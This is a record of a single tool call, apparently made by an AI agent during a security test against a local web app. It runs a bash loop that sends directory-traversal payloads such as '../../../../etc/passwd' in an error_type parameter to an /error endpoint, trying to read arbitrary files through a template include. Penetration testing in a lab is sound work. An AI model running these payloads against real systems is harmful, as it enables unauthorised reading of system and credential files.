# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 error_type 作为模板包含路径的目录穿越读取任意文件","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 for t in '../../../../etc/passwd' '/etc/passwd' 'passwd' '../../../../../../etc/passwd' 'not_implemented.html/../../etc/passwd'; do echo \"===== error_type=$t\"; curl -s -o /tmp/o2.html -w 'HTTP %{http_code} len=%{size_download}\\n' -b cj.txt --get --data-urlencode \"error_type=$t\" --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error'; sed -n '28,40p' /tmp/o2.html; done","timeout":60},"identifier":"error_type_traversal"}
```

